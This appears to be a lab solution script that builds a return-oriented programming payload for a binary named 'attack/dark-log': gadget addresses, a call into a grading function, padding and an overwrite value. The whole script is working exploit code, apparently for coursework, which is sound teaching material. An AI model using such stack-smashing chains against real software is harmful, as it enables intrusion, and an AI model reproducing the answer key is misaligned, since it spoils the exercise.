#!/usr/bin/env python3
"""Task 4: build the payload for attack/dark-log.

TODO: replace the empty payload with the bytes required by the lab.
"""
import struct
import sys

POP_RDI = 0x4018A3
RET = 0x4018A4 
GRADE_EVAL = 0x401677
def p64(value: int) -> bytes:
    return struct.pack("<Q", value)
chain = p64(POP_RDI) + p64(4) + p64(RET) + p64(GRADE_EVAL) + p64(0)
payload = chain + b"B" * (256 - len(chain)) + struct.pack("<i", 0xA8)

sys.stdout.buffer.write(payload)
